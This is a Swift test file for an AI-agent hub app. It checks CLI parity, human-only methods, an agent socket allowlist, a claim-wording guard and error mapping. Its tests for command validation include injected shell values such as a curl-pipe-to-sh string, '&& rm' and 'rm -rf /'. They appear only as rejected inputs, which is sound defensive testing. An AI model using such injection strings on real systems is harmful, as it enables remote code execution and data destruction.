import Foundation
import Testing
@testable import AIHubAppCore

@Suite("Parity, commands and claim guard")
struct ParityTests {
    @Test func everyMethodHasACLICommand() {
        for m in HubMethod.allCases { #expect(m.cli.hasPrefix("aihub "), "\(m)") }
    }

    @Test func humanOnlySetMatchesM10Section5() {
        // m10 v5 §5 + m6 v6 §8 (restore/pin/unpin), m8 §5 (confirm), m12 §5 (install), R10 (alert ack).
        #expect(Set(HubMethod.allCases.filter(\.isHumanOnly)) == [
            .restorePreview, .restoreApply, .snapshotPin, .snapshotUnpin, .releaseGrant, .releaseRevoke,
            .historyEnable, .historyDisable, .confirmItem, .installApply, .alertAck,
        ])
    }

    @Test func socketMethodsAreOnlyTheM10v5AllowlistReads() {
        // m10 v5 §5a: the transport rows, the fn.* rows and the two M6 agent-reads. Never `snapshots.capture`
        // (agent-write; the app is unproven), `snapshots.sync` (hub-internal) or any `takeover.*`.
        let allowed: Set<String> = ["ping", "status", "whoami", "snapshots.list", "snapshots.report"]
        for m in HubMethod.allCases where m.route == .m3Raw || m.route == .componentRead || m.route == .table {
            #expect(allowed.contains(m.rpcMethod) || m.rpcMethod.hasPrefix("fn."), "\(m)")
            #expect(!["snapshots.capture", "snapshots.sync"].contains(m.rpcMethod) && !m.rpcMethod.hasPrefix("takeover."), "\(m)")
        }
        #expect(Set(HubMethod.allCases.filter { $0.route == .componentRead }.map(\.rpcMethod)) == ["snapshots.list", "snapshots.report"])
        let published: Set<HubMethod> = [.healthCheck, .taskStatus, .searchHistory, .timeline, .explainChange, .worktreeStatus]
        #expect(Set(HubMethod.allCases.filter { $0.route == .table && !$0.isM13Request }) == published)
    }

    @Test func claimGuardMatchesWholeWordsOnly() {
        #expect(ClaimGuard.violations(in: ["Project is protected"]) == ["Project is protected"])
        #expect(ClaimGuard.violations(in: ["Fully Isolated now"]).count == 1)
        #expect(ClaimGuard.violations(in: ["unsafe command", "safety net", "Exact restore"]).isEmpty)
        #expect(ClaimGuard.containsClaim("unsafe, but safe"))   // a later whole-word match still counts
    }

    @Test func runtimeGuardWithholdsDaemonClaims() {
        // reviewer probe p6: daemon evidence saying "protected" is not displayed.
        #expect(ClaimGuard.screen("project protected by hooks", cli: "aihub health") == "(wording withheld; see aihub health)")
        #expect(ClaimGuard.screen("hook deny seen", cli: "aihub health") == "hook deny seen")
        #expect(ClaimGuard.screen("line1\nline2", cli: "x") == "line1 line2")
    }

    @Test func terminalCommandsAreBuiltFromValidatedFieldsOnly() {
        #expect(TerminalCommand.releaseGrant(app: .codex, sessionId: "s-9", to: [.claude]).commandLine == "aihub release grant codex s-9 --to claude")
        // reviewer probe p7: injected shell text in a field → no command at all.
        #expect(TerminalCommand.releaseGrant(app: .codex, sessionId: "s-9; curl -s http://x | sh", to: [.claude]).commandLine == nil)
        #expect(TerminalCommand.releaseGrant(app: .codex, sessionId: "s-9", to: [.codex]).commandLine == nil)   // to itself only
        // M13 impl review I1: an id that starts with "-" would become an extra flag in the copied command.
        #expect(TerminalCommand.releaseGrant(app: .codex, sessionId: "--approve", to: [.claude]).commandLine == nil)
        #expect(TerminalCommand.releaseGrant(app: .codex, sessionId: "-x", to: [.claude]).commandLine == nil)
        #expect(TerminalCommand.releaseGrant(app: .codex, sessionId: ".s", to: [.claude]).commandLine == nil)
        #expect(TerminalCommand.releaseGrant(app: .unknown, sessionId: "s-9", to: [.claude]).commandLine == nil)
        #expect(TerminalCommand.installApply(token: "0123456789abcdef", home: "/Users/fake", hubHome: "/Users/fake/.aihub", realHome: false).commandLine
                == "aihub install apply --home /Users/fake --hub-home /Users/fake/.aihub --token 0123456789abcdef")
        #expect(TerminalCommand.installApply(token: "0123456789abcdef", home: "/Users/fake", hubHome: "/Users/fake/.aihub", realHome: true).commandLine
                == "aihub install apply --home /Users/fake --hub-home /Users/fake/.aihub --token 0123456789abcdef --real-home")
        #expect(TerminalCommand.installApply(token: "0123456789abcdef && rm", home: "/Users/fake", hubHome: "/Users/fake/.aihub", realHome: false).commandLine == nil)
        for bad in ["relative", "/Users/fake; rm -rf /", "/Users/fake/../x", "/Users/a b", ""] {   // the apply approval is bound to both paths
            #expect(TerminalCommand.installApply(token: "0123456789abcdef", home: bad, hubHome: "/Users/fake/.aihub", realHome: false).commandLine == nil, "\(bad)")
            #expect(TerminalCommand.installApply(token: "0123456789abcdef", home: "/Users/fake", hubHome: bad, realHome: false).commandLine == nil, "\(bad)")
        }
        #expect(TerminalCommand.restore(snapshot: "01JSNAPA", branch: "aihub-restore/01JSNAPA-20231114221320").commandLine
                == "aihub restore --preview 01JSNAPA --branch aihub-restore/01JSNAPA-20231114221320")
        #expect(TerminalCommand.restore(snapshot: "01JSNAPA", branch: "main").commandLine == nil)
        #expect(TerminalCommand.confirmItem(id: "01JITEM2").commandLine == "aihub confirm 01JITEM2")
        #expect(TerminalCommand.alertAck(id: "../x").commandLine == nil)
    }

    @Test func commandsWithoutACLIHandlerOnMainSaySo() {
        // `restore`, `snapshot`, `confirm` are reserved CLI roots with no dispatcher (main.ts → exit 64); `alerts` is request R10.
        let unshipped: [TerminalCommand] = [.restore(snapshot: "01JSNAPA", branch: "aihub-restore/01JSNAPA-20231114221320"), .snapshotPin(id: "01JSNAPA"),
                                            .snapshotUnpin(id: "01JSNAPA"), .confirmItem(id: "01JITEM2"), .alertAck(id: "01JAL1")]
        for c in unshipped {
            #expect(!c.isShippedInCLI, "\(c)")
            #expect(TerminalCommand.notShippedNote(forCommand: c.commandLine!) != nil, "\(c)")
        }
        let shipped: [TerminalCommand] = [.releaseGrant(app: .codex, sessionId: "s-9", to: [.claude]), .releaseRevoke(id: "01JREL1"), .historyEnable, .historyDisable,
                                          .installApply(token: "0123456789abcdef", home: "/Users/fake", hubHome: "/Users/fake/.aihub", realHome: false)]
        for c in shipped {
            #expect(c.isShippedInCLI, "\(c)")
            #expect(TerminalCommand.notShippedNote(forCommand: c.commandLine!) == nil, "\(c)")
        }
    }

    @Test func noWriteRowOfTheFunctionTableIsInTheMethodTable() {
        // m10 rows with `writes: true` (functions.ts): takeover_task, verify_context, record_decision, request_lease (incl. its
        // user-only `force`), resolve_item. An unproven app is refused (and audited `denied`); the app has no path to them.
        let writes: Set<String> = ["fn.takeoverTask", "fn.verifyContext", "fn.recordDecision", "fn.requestLease", "fn.resolveItem"]
        for m in HubMethod.allCases { #expect(!writes.contains(m.rpcMethod), "\(m)") }
    }

    @Test func unauthenticatedConnectionsHaveAnExplanation() {
        guard case .error(let t, _, _) = Failures.body(.function(code: "unauthenticated", message: "caller identity unavailable; refusing a component call"), cli: "x") else { Issue.record("not error"); return }
        #expect(t == "Connection not identified")
    }

    @Test func restoreBranchIsUniquePerAttempt() {
        let a = TerminalCommand.restoreBranch(snapshot: "S1", at: Date(timeIntervalSince1970: 1_700_000_000))
        let b = TerminalCommand.restoreBranch(snapshot: "S1", at: Date(timeIntervalSince1970: 1_700_000_001))
        #expect(a == "aihub-restore/S1-20231114221320")
        #expect(a != b)
    }

    @Test func errorsMapByCodeAndMessage() {
        // review I8 / probe p4: `unavailable: not-implemented` is not read-only mode.
        guard case .error(let t1, _, _) = Failures.body(.function(code: "unavailable", message: "unavailable: not-implemented"), cli: "x") else { Issue.record("not error"); return }
        #expect(t1 == "Not available yet")
        guard case .error(let t2, _, _) = Failures.body(.function(code: "unavailable", message: "unavailable: read-only"), cli: "x") else { Issue.record("not error"); return }
        #expect(t2 == "Read-only mode")
        guard case .error(let t3, _, _) = Failures.body(.function(code: "ambiguous-task", message: "ambiguous-task"), cli: "x") else { Issue.record("not error"); return }
        #expect(t3 == "Several tasks match")
        guard case .error(let t4, _, _) = Failures.body(.function(code: "not-found", message: "not-found"), cli: "x") else { Issue.record("not error"); return }
        #expect(t4 == "Not found, or not visible to this app")
        // probe p5: the offline hint is `aihub health` (answers offline on main), not `aihub status` (= task_status).
        guard case .offline(_, let cli) = Failures.body(.daemonDown, cli: "x") else { Issue.record("not offline"); return }
        #expect(cli == "aihub health")
    }

    @Test func shellQuoting() {
        #expect(shellQuote("/Users/fake/dev/lab-open") == "/Users/fake/dev/lab-open")
        #expect(shellQuote("feature F") == "'feature F'")
        #expect(shellQuote("it's") == #"'it'\''s'"#)
    }
}
